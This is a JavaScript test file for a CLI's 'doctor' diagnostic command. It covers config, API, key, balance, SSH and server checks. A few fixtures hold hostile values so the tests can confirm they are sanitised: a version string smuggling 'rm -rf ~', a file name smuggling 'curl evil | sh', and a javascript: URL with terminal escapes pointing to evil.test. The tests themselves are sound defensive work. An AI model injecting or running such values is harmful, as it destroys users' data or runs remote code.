import { createHash, generateKeyPairSync } from "node:crypto";
import { chmod, mkdir, mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { beforeEach, describe, expect, it, vi } from "vitest";
import { main } from "./cli.js";
import { publicKeyFingerprint, shownOrigin } from "./commands-doctor.js";
import {
  BLOCK_END,
  BLOCK_START,
  buildSshConfig,
} from "./commands-ssh-config.js";
import { CLI_VERSION } from "./constants.js";

/** A fresh ed25519 public key line and its fingerprint, computed here independently of the code under test. */
function newPublicKey(comment = "me@laptop") {
  const der = generateKeyPairSync("ed25519").publicKey.export({
    type: "spki",
    format: "der",
  });
  const raw = der.subarray(der.length - 32);
  const str = (/** @type {Buffer} */ b) => {
    const len = Buffer.alloc(4);
    len.writeUInt32BE(b.length);
    return Buffer.concat([len, b]);
  };
  const blob = Buffer.concat([str(Buffer.from("ssh-ed25519")), str(raw)]);
  return {
    line: `ssh-ed25519 ${blob.toString("base64")} ${comment}\n`,
    fingerprint: `SHA256:${createHash("sha256").update(blob).digest("base64").replace(/=+$/, "")}`,
  };
}

const NOW = Date.now();
const FULL_ME = {
  org: { id: "org_1", name: "Acme", slug: "acme", status: "active" },
  key: {
    id: "key_1",
    name: "laptop",
    prefix: "apc_live_ab",
    scope: "full",
    creatorRole: "owner",
    expiresAt: null,
    permissions: ["servers.view"],
  },
  balance: {
    balanceUsd: "50.000000",
    burnPerHourUsd: "0.500000",
    runwayHours: 100,
    state: "ok",
    graceUntil: null,
  },
};

/**
 * The fake API (and the site's /downloads/latest.json), with a Date header on every answer.
 * @param {{ routes?: Record<string, { status?: number, body?: unknown, text?: string }>, date?: string, fail?: boolean }} [o]
 */
function fakeApi(o = {}) {
  /** @type {{ method: string, path: string, auth: string | undefined }[]} */
  const calls = [];
  /** @type {Record<string, { status?: number, body?: unknown, text?: string }>} */
  const routes = {
    "GET /downloads/latest.json": { body: { version: CLI_VERSION, files: [] } },
    "GET /api/v1/me": { body: FULL_ME },
    "GET /api/v1/ssh-keys": { body: { keys: [] } },
    "GET /api/v1/servers": { body: { servers: [] } },
    "GET /api/v1/deployments": { body: { deployments: [] } },
    ...o.routes,
  };
  const fn = vi.fn(async (/** @type {any} */ url, /** @type {any} */ init) => {
    const u = new URL(String(url));
    const method = init?.method ?? "GET";
    calls.push({
      method,
      path: u.pathname,
      auth: init?.headers?.authorization,
    });
    if (o.fail) {
      throw Object.assign(new TypeError("fetch failed"), {
        cause: { code: "ENOTFOUND" },
      });
    }
    const status = u.searchParams.get("status");
    const a =
      routes[`${method} ${u.pathname}?status=${status}`] ??
      routes[`${method} ${u.pathname}`];
    const headers = { date: o.date ?? new Date().toUTCString() };
    if (!a) {
      return new Response("<html>not here</html>", { status: 404, headers });
    }
    return new Response(a.text ?? JSON.stringify(a.body ?? {}), {
      status: a.status ?? 200,
      headers,
    });
  });
  return {
    fetch: /** @type {typeof fetch} */ (/** @type {unknown} */ (fn)),
    calls,
  };
}

/** @type {string} */
let home;
/** @type {string} */
let cfgDir;
beforeEach(async () => {
  home = await mkdtemp(join(tmpdir(), "apidly-doctor-"));
  cfgDir = join(home, ".config", "apidly");
  await mkdir(join(home, ".ssh"), { recursive: true, mode: 0o700 });
});

/** Save a config file the way `apidly init` does. @param {unknown} [cfg] @param {number} [mode] */
async function saveConfig(cfg = { apiKey: "apc_live_saved" }, mode = 0o600) {
  await mkdir(cfgDir, { recursive: true, mode: 0o700 });
  const file = join(cfgDir, "config.json");
  await writeFile(file, typeof cfg === "string" ? cfg : JSON.stringify(cfg));
  await chmod(file, mode);
  return file;
}

/** A key pair in ~/.ssh: the .pub and a private key file nobody can read (the doctor must never open it). */
async function localPair(name = "id_ed25519", withPrivate = true) {
  const k = newPublicKey();
  await writeFile(join(home, ".ssh", `${name}.pub`), k.line);
  if (withPrivate) {
    const priv = join(home, ".ssh", name);
    await writeFile(priv, "PRIVATE KEY CONTENT MUST NOT BE READ");
    await chmod(priv, 0o000);
  }
  return k;
}

/**
 * @param {string[]} argv
 * @param {{ api?: ReturnType<typeof fakeApi>, env?: Record<string, string>, ssh?: boolean, agent?: string }} [o]
 */
async function run(argv, o = {}) {
  /** @type {string[]} */ const out = [];
  /** @type {string[]} */ const err = [];
  /** @type {string[][]} */ const spawned = [];
  const api = o.api ?? fakeApi();
  const code = await main(argv, {
    out: (s) => out.push(s),
    err: (s) => err.push(s),
    interactive: false,
    sleep: async () => {},
    onInterrupt: () => () => {},
    fetch: api.fetch,
    captureProcess: async (c, a) => {
      spawned.push([c, ...a]);
      if (c === "ssh") {
        if (o.ssh === false) {
          throw new Error("Could not run ssh: spawn ssh ENOENT");
        }
        return {
          code: 0,
          stdout: "",
          stderr: "OpenSSH_9.8p1, LibreSSL 3.3.6\n",
        };
      }
      if (c === "ssh-add") {
        return o.agent === undefined
          ? { code: 1, stdout: "", stderr: "The agent has no identities." }
          : { code: 0, stdout: o.agent, stderr: "" };
      }
      return { code: 127, stdout: "", stderr: "" };
    },
    env: {
      HOME: home,
      APIDLY_CONFIG_DIR: cfgDir,
      APIDLY_API_URL: "https://apidly.test",
      SHELL: "/bin/zsh",
      ...o.env,
    },
  });
  const text = out.join("\n");
  return {
    code,
    out: text,
    err: err.join("\n"),
    spawned,
    calls: api.calls,
    /** @type {{ check: string, title: string, status: string, message: string, fix?: string }[]} */
    findings: argv.includes("--json") ? JSON.parse(text) : [],
  };
}

/** The findings of one check. @param {Awaited<ReturnType<typeof run>>} r @param {string} check */
const of = (r, check) => r.findings.filter((f) => f.check === check);
/** The one finding of a check. @param {Awaited<ReturnType<typeof run>>} r @param {string} check */
const one = (r, check) => {
  const f = of(r, check);
  expect(f, check).toHaveLength(1);
  return /** @type {NonNullable<(typeof f)[0]>} */ (f[0]);
};

/** A setup where every check passes. */
async function healthy() {
  await saveConfig();
  const k = await localPair();
  await writeFile(
    join(home, ".zshrc"),
    "export PATH=$PATH\nsource <(apidly completion zsh)\n"
  );
  return fakeApi({
    routes: {
      "GET /api/v1/ssh-keys": {
        body: {
          keys: [{ id: "ssh_1", name: "laptop", fingerprint: k.fingerprint }],
        },
      },
    },
  });
}

describe("apidly doctor", () => {
  it("passes every check on a healthy setup and exits 0", async () => {
    const r = await run(["doctor", "--json"], { api: await healthy() });
    expect(r.code).toBe(0);
    expect(r.findings.map((f) => f.check)).toEqual([
      "version",
      "config",
      "api",
      "key",
      "balance",
      "ssh-keys",
      "ssh",
      "servers",
      "ssh-config",
      "completion",
    ]);
    expect(r.findings.filter((f) => f.status !== "ok")).toEqual([]);
    expect(one(r, "ssh-keys").message).toContain("~/.ssh/id_ed25519");
    expect(one(r, "key").message).toContain("scope full");
    expect(one(r, "key").message).toContain("creator role owner");
    // Only GET requests, all to the configured host, and nothing but the API and latest.json.
    expect(r.calls.every((c) => c.method === "GET")).toBe(true);
    expect([...new Set(r.calls.map((c) => c.path))].sort()).toEqual([
      "/api/v1/deployments",
      "/api/v1/me",
      "/api/v1/servers",
      "/api/v1/ssh-keys",
      "/downloads/latest.json",
    ]);
    // latest.json is fetched without the key.
    expect(
      r.calls.find((c) => c.path === "/downloads/latest.json")?.auth
    ).toBeUndefined();
  });

  it("prints a table with one line per check, the fix under it and a summary", async () => {
    const api = fakeApi({
      routes: {
        "GET /api/v1/me": {
          body: {
            ...FULL_ME,
            balance: {
              ...FULL_ME.balance,
              balanceUsd: "0.40",
              runwayHours: null,
            },
          },
        },
      },
    });
    const r = await run(["doctor"], {
      api,
      env: { APIDLY_API_KEY: "apc_live_env" },
    });
    expect(r.code).toBe(1);
    expect(r.err).toBe("");
    expect(r.out).toMatch(/^problem {2}Balance +Your balance is \$0\.40/m);
    expect(r.out).toContain("Fix: https://apidly.test/console/billing");
    expect(r.out).toMatch(/^ok +ssh program/m);
    expect(r.out).toContain(
      "Optional: echo 'source <(apidly completion zsh)' >> ~/.zshrc"
    );
    expect(r.out).toMatch(/\d problems?, \d warnings?\.$/);
  });

  describe("CLI version", () => {
    it("warns when a newer version is published, with the command that installs it", async () => {
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /downloads/latest.json": {
              body: {
                version: "99.0.0",
                files: [{ kind: "cli", name: "apidly-cli-99.0.0.tgz" }],
              },
            },
          },
        }),
        env: { APIDLY_API_KEY: "apc_live_env" },
      });
      const f = one(r, "version");
      expect(f.status).toBe("warning");
      expect(f.message).toContain(`You run ${CLI_VERSION}; 99.0.0 is out`);
      expect(f.fix).toBe(
        "curl -fsSLO https://apidly.test/downloads/apidly-cli-99.0.0.tgz && npm install -g ./apidly-cli-99.0.0.tgz"
      );
    });

    it("never prints raw strings of latest.json into the install command", async () => {
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /downloads/latest.json": {
              body: {
                version: "99.0.0\u001b[2J; rm -rf ~",
                files: [{ kind: "cli", name: "x.tgz; curl evil | sh" }],
              },
            },
          },
        }),
        env: { APIDLY_API_KEY: "apc_live_env" },
      });
      const f = one(r, "version");
      expect(f.message).toContain(`You run ${CLI_VERSION}; 99.0.0 is out`);
      expect(f.message).not.toContain("\u001b");
      expect(f.fix).toBe(
        "curl -fsSLO https://apidly.test/downloads/apidly-cli-99.0.0.tgz && npm install -g ./apidly-cli-99.0.0.tgz"
      );
    });

    it("warns when the latest version cannot be read", async () => {
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /downloads/latest.json": { status: 500, text: "oops" },
          },
        }),
        env: { APIDLY_API_KEY: "apc_live_env" },
      });
      expect(one(r, "version").status).toBe("warning");
      expect(one(r, "version").fix).toBe("https://apidly.test/docs/cli");
    });

    it("is ok on a build newer than the published one", async () => {
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /downloads/latest.json": { body: { version: "0.0.1" } },
          },
        }),
        env: { APIDLY_API_KEY: "apc_live_env" },
      });
      expect(one(r, "version").status).toBe("ok");
    });
  });

  describe("config file", () => {
    it("is ok without a file when the key comes from APIDLY_API_KEY", async () => {
      const r = await run(["doctor", "--json"], {
        env: { APIDLY_API_KEY: "apc_live_env" },
      });
      expect(one(r, "config").status).toBe("ok");
      expect(one(r, "config").message).toContain("APIDLY_API_KEY");
      expect(one(r, "key").message).toContain("from APIDLY_API_KEY");
    });

    it("warns without a file and reports the missing key as a problem", async () => {
      const r = await run(["doctor", "--json"]);
      expect(r.code).toBe(1);
      expect(one(r, "config")).toMatchObject({
        status: "warning",
        fix: "apidly init",
      });
      expect(one(r, "key")).toMatchObject({
        status: "problem",
        fix: "apidly init",
      });
      // No key: the account checks do not run, the local ones still do.
      expect(of(r, "balance")).toEqual([]);
      expect(of(r, "servers")).toEqual([]);
      expect(one(r, "ssh").status).toBe("ok");
      expect(one(r, "api").status).toBe("ok");
    });

    it("reports a file that is not JSON as a problem", async () => {
      await saveConfig("{not json");
      const r = await run(["doctor", "--json"]);
      expect(one(r, "config")).toMatchObject({
        status: "problem",
        fix: "apidly logout && apidly init",
      });
    });

    it.skipIf(process.platform === "win32")(
      "warns when other users can read the file, with the chmod that fixes it",
      async () => {
        const file = await saveConfig(undefined, 0o644);
        const r = await run(["doctor", "--json"]);
        expect(one(r, "config")).toMatchObject({
          status: "warning",
          fix: `chmod 600 ${file}`,
        });
        expect(one(r, "config").message).toContain("mode 644");
        // The command prints no extra stderr warning of its own: the finding is the warning.
        expect(r.err).toBe("");
      }
    );
  });

  describe("API connection", () => {
    it("reports an unreachable API as a problem and exits 1", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({ fail: true }),
      });
      expect(r.code).toBe(1);
      expect(one(r, "api").status).toBe("problem");
      expect(one(r, "api").message).toContain(
        "Could not reach https://apidly.test"
      );
      expect(one(r, "version").status).toBe("warning");
      expect(of(r, "balance")).toEqual([]);
    });

    it("reports a host that is not the API", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: { "GET /api/v1/me": { status: 404, text: "<html>" } },
        }),
      });
      expect(one(r, "api")).toMatchObject({
        status: "problem",
        fix: "apidly config set api-url https://apidly.com",
      });
    });

    it("reports an address that is not a URL instead of refusing to start", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        env: { APIDLY_API_URL: "apidly" },
      });
      expect(r.code).toBe(1);
      expect(one(r, "api")).toMatchObject({
        status: "problem",
        fix: "apidly config set api-url https://apidly.com",
      });
      expect(r.calls).toEqual([]);
    });

    it("refuses a non-http(s) address with a plain line that does not echo it", async () => {
      await saveConfig();
      const evil =
        "javascript://x\u001b]8;;https://evil.test\u0007click\u001b[2J";
      const r = await run(["doctor", "--json"], {
        env: { APIDLY_API_URL: evil },
      });
      expect(r.code).toBe(1);
      expect(one(r, "api")).toMatchObject({
        status: "problem",
        message:
          "The API address (from --api-url, APIDLY_API_URL or the saved config) is not an http:// or https:// address, so it is not used.",
      });
      expect(r.calls).toEqual([]);
      expect(r.out).not.toContain("javascript");
      expect(r.out).not.toContain("evil.test");
      expect(r.out).not.toMatch(/\u001b|\\u001b/);
      const plain = await run(["doctor"], { env: { APIDLY_API_URL: evil } });
      expect(`${plain.out}${plain.err}`).not.toMatch(
        /\u001b|\u0007|javascript|evil\.test/
      );
    });

    it("prints only the parsed origin of the address, never its path, query or credentials", () => {
      expect(shownOrigin("https://user:pw@apidly.test:8443/a/b?c=d#e")).toBe(
        "https://apidly.test:8443"
      );
      expect(shownOrigin("https://apidly.test/\u001b[31mred")).toBe(
        "https://apidly.test"
      );
      expect(shownOrigin("ftp://apidly.test")).toBeNull();
      expect(shownOrigin("file:///etc/passwd")).toBeNull();
      expect(shownOrigin("apidly")).toBeNull();
    });

    it("warns when the clock is far from the API's", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({ date: new Date(NOW - 3_600_000).toUTCString() }),
      });
      expect(one(r, "api").status).toBe("warning");
      expect(one(r, "api").message).toMatch(/clock is \d+ seconds ahead of it/);
      expect(one(r, "api").fix).toBeTruthy();
    });
  });

  describe("API key", () => {
    it("reports a refused key as a problem", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/me": {
              status: 401,
              body: {
                error: { code: "unauthenticated", message: "Invalid key." },
              },
            },
          },
        }),
      });
      expect(one(r, "api").status).toBe("ok");
      expect(one(r, "key")).toMatchObject({
        status: "problem",
        fix: "apidly init",
      });
      expect(one(r, "key").message).toContain("the saved config");
      expect(of(r, "balance")).toEqual([]);
    });

    it("notes what a read-only key cannot do, without calling it a problem", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/me": {
              body: {
                ...FULL_ME,
                key: { ...FULL_ME.key, scope: "read", creatorRole: "member" },
              },
            },
          },
        }),
      });
      const f = one(r, "key");
      expect(f.status).toBe("ok");
      expect(f.message).toContain("can only look");
      expect(f.message).toContain("cannot start, stop or delete servers");
      expect(f.fix).toBe("https://apidly.test/console/api-keys");
    });

    it("warns when the key expires within a week", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/me": {
              body: {
                ...FULL_ME,
                key: {
                  ...FULL_ME.key,
                  expiresAt: new Date(NOW + 2.5 * 86_400_000).toISOString(),
                },
              },
            },
          },
        }),
      });
      expect(one(r, "key").status).toBe("warning");
      expect(one(r, "key").message).toContain("expires in 2 days");
    });

    it("warns about a per-server token and skips the account checks", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/me": {
              body: {
                org: { id: "org_1", name: "Acme" },
                key: { kind: "server", id: "k", prefix: "aps_" },
                server: { id: "ins_1", label: "a", status: "running" },
              },
            },
          },
        }),
      });
      expect(one(r, "key").status).toBe("warning");
      expect(one(r, "key").message).toContain("server ins_1");
      expect(of(r, "balance")).toEqual([]);
    });
  });

  describe("balance", () => {
    /** @param {Record<string, unknown>} balance */
    const withBalance = (balance) =>
      fakeApi({
        routes: {
          "GET /api/v1/me": {
            body: { ...FULL_ME, balance: { ...FULL_ME.balance, ...balance } },
          },
        },
      });

    it("is a problem below the $1 a launch needs", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: withBalance({ balanceUsd: "0.20", runwayHours: null }),
      });
      expect(one(r, "balance")).toMatchObject({
        status: "problem",
        fix: "https://apidly.test/console/billing",
      });
    });

    it("warns when the balance lasts less than an hour at the current burn", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: withBalance({
          balanceUsd: "1.50",
          burnPerHourUsd: "3.00",
          runwayHours: 0.5,
        }),
      });
      expect(one(r, "balance")).toMatchObject({
        status: "warning",
        fix: "apidly topup 20 --accept-terms",
      });
      expect(one(r, "balance").message).toContain("0.5 hours");
    });

    it("is ok with a long runway, and when nothing costs money", async () => {
      await saveConfig();
      expect(one(await run(["doctor", "--json"]), "balance").status).toBe("ok");
      const idle = await run(["doctor", "--json"], {
        api: withBalance({ runwayHours: null }),
      });
      expect(one(idle, "balance").message).toContain(
        "nothing is costing money"
      );
    });
  });

  describe("SSH keys", () => {
    it("is a problem when the account has no SSH key, naming the local .pub to upload", async () => {
      await saveConfig();
      await localPair("id_work");
      const r = await run(["doctor", "--json"]);
      expect(one(r, "ssh-keys")).toMatchObject({
        status: "problem",
        fix: "apidly ssh-keys add ~/.ssh/id_work.pub --name id_work",
      });
    });

    it("is a problem when no account key has its private key here", async () => {
      await saveConfig();
      await localPair();
      const other = newPublicKey();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/ssh-keys": {
              body: {
                keys: [
                  {
                    id: "ssh_9",
                    name: "desktop",
                    fingerprint: other.fingerprint,
                  },
                ],
              },
            },
          },
        }),
      });
      expect(one(r, "ssh-keys").status).toBe("problem");
      expect(one(r, "ssh-keys").message).toContain(
        "None of the 1 SSH key on your account"
      );
    });

    it("says so when only the .pub of an account key is here", async () => {
      await saveConfig();
      const k = await localPair("id_rsa", false);
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/ssh-keys": {
              body: {
                keys: [
                  { id: "ssh_1", name: "old", fingerprint: k.fingerprint },
                ],
              },
            },
          },
        }),
      });
      expect(one(r, "ssh-keys").status).toBe("problem");
      expect(one(r, "ssh-keys").message).toContain("not its private key");
    });

    it("accepts a key held by the ssh-agent", async () => {
      await saveConfig();
      const k = newPublicKey();
      const r = await run(["doctor", "--json"], {
        env: { SSH_AUTH_SOCK: join(home, "agent.sock") },
        agent: `256 ${k.fingerprint} me@laptop (ED25519)\n`,
        api: fakeApi({
          routes: {
            "GET /api/v1/ssh-keys": {
              body: {
                keys: [
                  { id: "ssh_1", name: "yubikey", fingerprint: k.fingerprint },
                ],
              },
            },
          },
        }),
      });
      expect(one(r, "ssh-keys").status).toBe("ok");
      expect(one(r, "ssh-keys").message).toContain("the ssh-agent");
      expect(r.spawned).toContainEqual(["ssh-add", "-l", "-E", "sha256"]);
    });

    it("does not ask an ssh-agent that is not there", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"]);
      expect(r.spawned.some((c) => c[0] === "ssh-add")).toBe(false);
    });

    it("offline, warns when there is no key pair at all and suggests making one", async () => {
      const r = await run(["doctor", "--json", "--offline"]);
      expect(one(r, "ssh-keys").status).toBe("warning");
      expect(one(r, "ssh-keys").fix).toContain("ssh-keygen -t ed25519");
    });

    it("computes fingerprints the way ssh-keygen and the API do", () => {
      const k = newPublicKey();
      expect(publicKeyFingerprint(k.line)).toBe(k.fingerprint);
      expect(
        publicKeyFingerprint("-----BEGIN OPENSSH PRIVATE KEY-----")
      ).toBeNull();
      expect(publicKeyFingerprint("ssh-ed25519 !!!")).toBeNull();
    });
  });

  describe("ssh program", () => {
    it("is a problem when ssh is missing", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], { ssh: false });
      expect(r.code).toBe(1);
      expect(one(r, "ssh").status).toBe("problem");
      expect(one(r, "ssh").fix).toBeTruthy();
    });

    it("names the installed version", async () => {
      const r = await run(["doctor", "--json", "--offline"]);
      expect(one(r, "ssh")).toMatchObject({
        status: "ok",
        message: "ssh is installed (OpenSSH_9.8p1).",
      });
    });
  });

  describe("servers", () => {
    it("warns about a launch waiting for approval and one that failed today, and ignores old failures", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/deployments?status=pending_approval": {
              body: {
                deployments: [
                  {
                    id: "dep_wait",
                    label: "big",
                    createdAt: new Date(NOW - 5 * 3_600_000).toISOString(),
                  },
                ],
              },
            },
            "GET /api/v1/deployments?status=failed": {
              body: {
                deployments: [
                  {
                    id: "dep_new",
                    label: "a",
                    reason: "no_capacity",
                    createdAt: new Date(NOW - 2 * 3_600_000).toISOString(),
                  },
                  {
                    id: "dep_old",
                    label: "b",
                    reason: "price_moved",
                    createdAt: new Date(NOW - 72 * 3_600_000).toISOString(),
                  },
                ],
              },
            },
          },
        }),
      });
      const f = of(r, "servers");
      expect(f).toHaveLength(2);
      expect(f[0]).toMatchObject({
        status: "warning",
        fix: "https://apidly.test/console/servers",
      });
      expect(f[0]?.message).toContain("dep_wait (big) has waited 5 hours");
      expect(f[1]).toMatchObject({
        status: "warning",
        fix: "apidly deployments again dep_new",
      });
    });

    it("says what to change for a launch closed because of its own image, command or disk", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/deployments?status=pending_approval": {
              body: { deployments: [] },
            },
            "GET /api/v1/deployments?status=failed": {
              body: {
                deployments: [
                  {
                    id: "dep_cmd",
                    label: "a",
                    reason: "command_not_found",
                    templateId: "tpl_1",
                    createdAt: new Date(NOW - 2 * 3_600_000).toISOString(),
                  },
                  {
                    id: "dep_disk",
                    label: "b",
                    reason: "disk_too_small",
                    templateId: "tpl_1",
                    createdAt: new Date(NOW - 3 * 3_600_000).toISOString(),
                  },
                ],
              },
            },
          },
        }),
      });
      const f = of(r, "servers");
      expect(f[0]?.message).toContain("start command was not found");
      // A wrong command is the template's to fix; trying the same launch again fails the same way.
      expect(f[0]?.fix).toBe("apidly templates show tpl_1");
      expect(f[1]?.message).toContain("choose a larger disk size");
    });

    it("is a problem when a server is in error", async () => {
      await saveConfig();
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: {
            "GET /api/v1/servers": {
              body: {
                servers: [
                  {
                    id: "ins_1",
                    label: "train",
                    status: "error",
                    statusMessage: "disk full",
                  },
                ],
              },
            },
          },
        }),
      });
      expect(one(r, "servers")).toMatchObject({
        status: "problem",
        fix: "apidly servers events ins_1",
      });
      expect(r.code).toBe(1);
    });
  });

  describe("ssh-config block", () => {
    const server = {
      id: "ins_1",
      label: "train",
      status: "running",
      connection: { ssh: { host: "1.2.3.4", port: 2222, user: "root" } },
    };
    /** @param {string} inner */
    const writeBlock = (inner) =>
      writeFile(
        join(home, ".ssh", "config"),
        `Host other\n  User me\n\n${BLOCK_START}\n${inner}\n${BLOCK_END}\n`
      );

    it("is ok and optional when the block was never written", async () => {
      const r = await run(["doctor", "--json", "--offline"]);
      expect(one(r, "ssh-config").status).toBe("ok");
      expect(one(r, "ssh-config").message).toContain("Not used");
    });

    it("is ok when the block matches the running servers", async () => {
      await saveConfig();
      await writeBlock(
        buildSshConfig([server], { identity: "~/.ssh/id_x" }).text
      );
      const r = await run(["doctor", "--json"], {
        api: fakeApi({
          routes: { "GET /api/v1/servers": { body: { servers: [server] } } },
        }),
      });
      expect(one(r, "ssh-config").status).toBe("ok");
      expect(one(r, "ssh-config").message).toContain("1 running server");
    });

    it("warns when the block is stale, keeping the -i it was written with", async () => {
      await saveConfig();
      await writeBlock(
        buildSshConfig([server], { identity: "~/.ssh/id_x" }).text
      );
      const r = await run(["doctor", "--json"]);
      expect(one(r, "ssh-config")).toMatchObject({
        status: "warning",
        fix: "apidly ssh-config --write -i ~/.ssh/id_x",
      });
    });

    it("offline, only says the block is there", async () => {
      await writeBlock("Host gone\n  HostName 9.9.9.9");
      const r = await run(["doctor", "--json", "--offline"]);
      expect(one(r, "ssh-config").status).toBe("ok");
      expect(one(r, "ssh-config").message).toContain("--offline");
    });
  });

  describe("shell completion", () => {
    it("is only a note when missing, with the line for the user's shell", async () => {
      const zsh = await run(["doctor", "--json", "--offline"]);
      expect(one(zsh, "completion")).toMatchObject({
        status: "ok",
        fix: "echo 'source <(apidly completion zsh)' >> ~/.zshrc",
      });
      const fish = await run(["doctor", "--json", "--offline"], {
        env: { SHELL: "/usr/bin/fish" },
      });
      expect(one(fish, "completion").fix).toBe(
        "apidly completion fish > ~/.config/fish/completions/apidly.fish"
      );
    });

    it("finds a fish completion file", async () => {
      await mkdir(join(home, ".config", "fish", "completions"), {
        recursive: true,
      });
      await writeFile(
        join(home, ".config", "fish", "completions", "apidly.fish"),
        "complete -c apidly"
      );
      const r = await run(["doctor", "--json", "--offline"]);
      expect(one(r, "completion").fix).toBeUndefined();
    });
  });

  describe("--offline", () => {
    it("sends no request and runs only the local checks", async () => {
      await saveConfig();
      await localPair();
      const r = await run(["doctor", "--json", "--offline"]);
      expect(r.calls).toEqual([]);
      expect(r.findings.map((f) => f.check)).toEqual([
        "config",
        "key",
        "ssh-keys",
        "ssh",
        "ssh-config",
        "completion",
      ]);
      expect(r.code).toBe(0);
      const table = await run(["doctor", "--offline"]);
      expect(table.out).toContain("Offline:");
    });

    it("takes no positional argument", async () => {
      const r = await run(["doctor", "now"]);
      expect(r.code).toBe(2);
    });
  });
});
